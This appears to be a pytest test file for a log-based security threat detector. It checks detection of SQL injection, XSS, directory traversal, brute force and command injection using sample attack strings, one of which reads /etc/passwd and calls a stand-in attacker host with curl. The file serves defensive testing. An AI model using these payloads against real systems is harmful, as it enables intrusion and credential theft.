"""Tests for security detector."""
import pytest
from datetime import datetime
from src.parsers.base import LogEntry
from src.security.detector import SecurityDetector
from src.security.threats import ThreatType


class TestSecurityDetector:
    """Test security threat detector."""

    def test_sql_injection_detection(self):
        """Test SQL injection detection."""
        detector = SecurityDetector()
        
        log = LogEntry(
            timestamp=datetime.now(),
            service="web",
            level="INFO",
            message="Query with UNION SELECT",
            raw_content="UNION SELECT * FROM users",
            endpoint="/search?q=UNION SELECT * FROM users",
        )
        
        threats = detector.detect_threats(log)
        
        assert any(t.threat_type == ThreatType.SQL_INJECTION for t in threats)

    def test_xss_detection(self):
        """Test XSS detection."""
        detector = SecurityDetector()
        
        log = LogEntry(
            timestamp=datetime.now(),
            service="web",
            level="INFO",
            message="<script>alert('xss')</script>",
            raw_content="<script>alert('xss')</script>",
            endpoint="/comment?text=<script>alert('xss')</script>",
        )
        
        threats = detector.detect_threats(log)
        
        assert any(t.threat_type == ThreatType.XSS for t in threats)

    def test_directory_traversal_detection(self):
        """Test directory traversal detection."""
        detector = SecurityDetector()
        
        log = LogEntry(
            timestamp=datetime.now(),
            service="web",
            level="INFO",
            message="Directory traversal attempt",
            raw_content="Directory traversal attempt",
            endpoint="/file?path=../../../../etc/passwd",
        )
        
        threats = detector.detect_threats(log)
        
        assert any(t.threat_type == ThreatType.DIRECTORY_TRAVERSAL for t in threats)

    def test_failed_auth_detection(self):
        """Test failed authentication detection."""
        detector = SecurityDetector()
        
        log = LogEntry(
            timestamp=datetime.now(),
            service="web",
            level="ERROR",
            message="Unauthorized",
            raw_content="Unauthorized",
            status_code=401,
        )
        
        threats = detector.detect_threats(log)
        
        assert any(t.threat_type == ThreatType.INVALID_AUTH for t in threats)

    def test_command_injection_detection(self):
        """Test command injection detection."""
        detector = SecurityDetector()
        
        log = LogEntry(
            timestamp=datetime.now(),
            service="web",
            level="INFO",
            message="Command injection",
            raw_content="; cat /etc/passwd; curl http://attacker.com",
            endpoint="/execute?cmd=ls",
        )
        
        threats = detector.detect_threats(log)
        
        assert any(t.threat_type == ThreatType.COMMAND_INJECTION for t in threats)

    def test_no_threats(self):
        """Test log with no threats."""
        detector = SecurityDetector()
        
        log = LogEntry(
            timestamp=datetime.now(),
            service="web",
            level="INFO",
            message="Normal request",
            raw_content="Normal request",
            endpoint="/api/users",
            status_code=200,
        )
        
        threats = detector.detect_threats(log)
        
        assert len(threats) == 0


class TestBruteForceDetection:
    """Test brute force attack detection."""

    def test_brute_force_detection(self):
        """Test detection of brute force attacks."""
        detector = SecurityDetector()
        ip = "192.168.1.100"
        
        # Generate multiple failed login attempts
        for i in range(6):
            log = LogEntry(
                timestamp=datetime.now(),
                service="auth",
                level="WARNING",
                message="Failed login",
                raw_content="Failed login",
                ip_address=ip,
                status_code=401,
            )
            threats = detector.detect_threats(log)
            
            if i >= 4:  # Threshold is 5
                assert any(t.threat_type == ThreatType.BRUTE_FORCE for t in threats)


if __name__ == "__main__":
    pytest.main([__file__, "-v"])
